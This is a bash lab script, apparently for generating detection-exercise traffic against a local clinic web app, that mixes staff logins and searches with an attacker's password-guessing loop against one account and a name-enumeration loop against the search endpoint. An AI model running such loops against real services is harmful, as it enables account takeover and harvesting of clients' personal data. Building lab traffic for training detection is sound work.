#!/usr/bin/env bash
# scenario.sh (LAB ONLY, 127.0.0.1): normal staff use, then an account takeover and client enumeration.
# Loopback source addresses play the actors: 127.0.0.10 = front-desk PC (bob), 127.0.0.50 = the attacker.
set -u
P=http://127.0.0.1:8080
staff() { curl -s --interface 127.0.0.10 -A "Mozilla/5.0 (clinic-pc)" -b /tmp/p5-staff -c /tmp/p5-staff "$@" -o /dev/null; }
atk()   { curl -s --interface 127.0.0.50 -A "python-requests/2.32.3" -b /tmp/p5-atk -c /tmp/p5-atk "$@" -o /dev/null; }
rm -f /tmp/p5-staff /tmp/p5-atk
staff -d user=bob -d password=lab-bob-2026 "$P/login"
for n in "Sam Rivera" "Luna" "Priya Chen"; do staff -G --data-urlencode "name=$n" "$P/search"; sleep 2; done
sleep 4
for pw in password 123456 welcome1 Summer2026 alice alice1 alice123 Password1 letmein clinic \
          examplevet vet2026 qwerty admin Welcome2026 alice2026 Alice1 changeme monkey dragon \
          sunshine iloveyou football baseball shadow master hello freedom whatever lab-alice; do
  atk -d user=alice -d "password=$pw" "$P/login"; sleep 0.3
done
for f in Sam Alex Jo Priya Lee Maria Tom Aisha Ben Chloe; do for l in Rivera Chen Patel Okafor; do
  atk -G --data-urlencode "name=$f $l" "$P/search"; sleep 0.15
done; done
sleep 3
staff -G --data-urlencode "name=Tom Patel" "$P/search"
